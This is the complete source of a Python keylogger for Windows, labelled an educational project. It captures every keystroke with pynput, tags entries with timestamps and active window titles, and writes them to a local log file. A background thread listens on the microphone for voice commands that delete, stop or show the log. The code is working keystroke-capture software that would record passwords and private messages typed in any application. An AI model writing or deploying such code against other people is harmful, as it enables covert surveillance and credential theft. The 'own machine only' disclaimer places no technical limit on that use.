# ============================================================
# Keylogger - Educational Cybersecurity Project
# Records keystrokes, active window, and timestamps to a log.
# Includes voice commands for control.
# For educational purposes only. Run only on your own machine.
# ============================================================

from pynput import keyboard       # Captures keyboard input
from datetime import datetime     # For timestamps
import win32gui                   # Gets active window title
import speech_recognition as sr   # Converts voice to text
import threading                  # Runs voice listener in background
import os                         # File and process operations
import subprocess                 # Opens external programs
import sounddevice as sd          # Records audio from microphone
import numpy as np                # Required by sounddevice

# --- Config ---
LOG_FILE = r"C:\Users\nabee\keylogger-project\keylog.txt"  # Hardcoded path so exe always saves here

class Keylogger:
    def __init__(self, log_file):
        self.log_file = log_file
        self.buffer = []
        self.listener = None

    def get_active_window(self):
        """Returns the title of the currently active window."""
        window = win32gui.GetForegroundWindow()
        return win32gui.GetWindowText(window)

    def write_log(self, text):
        """Writes a timestamped, window-tagged entry to the log file."""
        if not text.strip():
            return
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        window = self.get_active_window()
        with open(self.log_file, "a", encoding="utf-8") as f:
            f.write(f"[{timestamp}] [{window}] {text}\n")

    def flush_buffer(self):
        """Writes any remaining buffered characters to the log."""
        if self.buffer:
            self.write_log("".join(self.buffer))
            self.buffer = []

    def on_press(self, key):
        """
        Handles each key press event.
        Regular keys are buffered until a word boundary (space/enter).
        Special keys are logged immediately.
        """
        try:
            self.buffer.append(key.char)
        except AttributeError:
            if key == keyboard.Key.space:
                self.write_log("".join(self.buffer))
                self.buffer = []
            elif key == keyboard.Key.enter:
                self.write_log("".join(self.buffer) + " [ENTER]")
                self.buffer = []
            elif key == keyboard.Key.backspace:
                self.buffer = self.buffer[:-1]
            else:
                self.flush_buffer()
                self.write_log(f"[{key}]")

    def voice_listener(self):
        """
        Runs in a background thread.
        Continuously listens for voice commands and executes them.
        Available commands: 'delete log', 'stop keylogger', 'show log'
        """
        recognizer = sr.Recognizer()
        print("Voice commands active... (delete log / stop keylogger / show log)")

        while True:
            try:
                duration = 4
                sample_rate = 16000
                audio_data = sd.rec(int(duration * sample_rate), samplerate=sample_rate, channels=1, dtype='int16')
                sd.wait()
                audio_bytes = audio_data.tobytes()
                audio = sr.AudioData(audio_bytes, sample_rate, 2)
                command = recognizer.recognize_google(audio).lower()
                print(f"Heard: {command}")

                if "delete log" in command:
                    if os.path.exists(self.log_file):
                        os.remove(self.log_file)
                        print("Log deleted.")
                    else:
                        print("No log file found.")

                elif "stop keylogger" in command:
                    print("Stopping keylogger...")
                    self.flush_buffer()
                    os._exit(0)

                elif "show log" in command:
                    if os.path.exists(self.log_file):
                        subprocess.Popen(["notepad", self.log_file])
                    else:
                        print("No log file found.")

            except sr.UnknownValueError:
                pass
            except sr.RequestError:
                print("Mic error.")
            except Exception:
                pass

    def start(self):
        """Starts the voice listener thread and the keyboard listener."""
        print("Keylogger running...")
        voice_thread = threading.Thread(target=self.voice_listener, daemon=True)
        voice_thread.start()
        with keyboard.Listener(on_press=self.on_press) as listener:
            self.listener = listener
            listener.join()

# --- Entry Point ---
if __name__ == "__main__":
    keylogger = Keylogger(LOG_FILE)
    keylogger.start()